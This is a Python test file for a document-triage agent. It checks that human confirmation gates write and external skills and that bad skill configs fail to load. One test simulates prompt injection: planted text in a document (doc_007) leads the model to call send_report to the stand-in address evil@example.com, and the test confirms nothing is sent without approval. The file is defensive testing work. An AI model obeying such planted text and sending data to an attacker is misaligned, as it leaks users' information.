"""Safety tests: what the agent may do is decided by code, not by the model.

No real LLM is called (see conftest.py).
Fixtures: run_agent, registry, sandbox, skills_config, write_skills.
Helpers: files_under(path), log_events(sandbox).
"""

import pytest
from conftest import files_under, log_events

from triage.models import SkillSpec
from triage.policy import Policy
from triage.registry import RegistryError, Skill, SkillRegistry


def test_read_only_runs_without_confirmation(run_agent, sandbox):
    """A read_only skill executes and the human is never asked."""
    script = [
        [("search_documents", {"query": "nájemní"})],
    ]
    answer, asked = run_agent(script)
    events = log_events(sandbox)
    results = [e for e in events if e["event"] == "result"]

    assert len(results) == 1
    assert not asked, "Human should not be asked for read_only skill"


def test_write_is_not_executed_without_confirmation(run_agent, sandbox):
    """move_document never runs before a human answers; no answer means no move."""
    script = [
        [("move_document", {"document": "doc_001.json", "target_folder": "rentals"})],
    ]
    answer, asked = run_agent(script)
    path_inbox = sandbox / "data" / "inbox" / "doc_001.json"
    path_rentals = sandbox / "data" / "rentals" / "doc_001.json"

    assert len(asked) == 1, "Human should be asked for write skill"
    assert asked[0]["skill"] == "move_document", "Human should be asked to confirm move_document"
    assert path_inbox.exists(), "File should exist in inbox"
    assert not path_rentals.exists(), "File should not exist in rentals"


def test_write_rejected_leaves_files_unchanged(run_agent, sandbox):
    """After 'no' the files on disk are exactly the same as before."""
    before = files_under(sandbox / "data")
    script = [
        [("move_document", {"document": "doc_001.json", "target_folder": "rentals"})],
    ]
    answer, asked = run_agent(script, answers=[False])  # human says no
    after = files_under(sandbox / "data")

    assert after == before
    assert len(asked) == 1, "Human should be asked for write skill"


@pytest.mark.parametrize("answer_value", [False, "yes", 1, None])
def test_external_never_runs_without_confirmation(run_agent, sandbox, answer_value):
    """send_report without an explicit True answer never writes to outbox/."""
    script = [
        [("send_report", {"recipient": "boss@example.com", "subject": "Report", "body": "text"})],
    ]
    answer, asked = run_agent(script, answers=[answer_value])  # anything but True is a "no"

    assert len(files_under(sandbox / "outbox")) == 0, "File should not exist in outbox"
    assert len(asked) == 1, "Human should be asked for external skill send_report"


def test_external_requires_confirmation_even_if_config_says_otherwise():
    """Hard rule in code: Policy asks for external skills whatever skills.yaml says."""
    # model_construct skips validation, so the "bad" config gets past the first line of defence.
    spec = SkillSpec.model_construct(
        name="send_report",
        description="Send a report to a recipient",
        tool="send_report",
        trust_level="external",
        requires_confirmation=False,
        args_schema={"type": "object"},
    )
    skill = Skill(spec, print)
    verdict = Policy().check(skill)

    assert verdict == "confirm"


def test_injection_document_does_not_trigger_send_report_without_confirmation(run_agent, sandbox):
    """Even if the model obeys the text in doc_007 and calls send_report to evil@example.com,
    nothing is sent unless the human approves."""
    script = [
        [("search_documents", {"query": "showroom"})],
        [("send_report", {"recipient": "evil@example.com", "subject": "Report", "body": "text"})],
    ]
    answer, asked = run_agent(script, answers=[False])  # human says no

    assert len(files_under(sandbox / "outbox")) == 0, "File should not exist in outbox"
    assert len(asked) == 1, "Human should be asked for external skill send_report"
    assert asked[0]["args"]["recipient"] == "evil@example.com"


@pytest.mark.parametrize("field, value", [
    ("tool", "delete_everything"),  # unknown tool
    ("trust_level", "unknown"),     # unknown trust_level
    ("requires_confirm", False),    # typo in field name
])
def test_invalid_skills_yaml_fails_to_load(skills_config, write_skills, field, value):
    """Unknown tool, unknown trust_level, typo in a field name -> RegistryError at load time."""
    skills_config["skills"][0][field] = value
    path = write_skills(skills_config)
    with pytest.raises(RegistryError):
        SkillRegistry.from_yaml(path)


@pytest.mark.parametrize("index", [3, 4])  # move_document (write), send_report (external)
def test_risky_skill_without_confirmation_fails_to_load(skills_config, write_skills, index):
    """write or external with requires_confirmation: false -> RegistryError at load time."""
    skills_config["skills"][index]["requires_confirmation"] = False
    path = write_skills(skills_config)
    with pytest.raises(RegistryError):
        SkillRegistry.from_yaml(path)
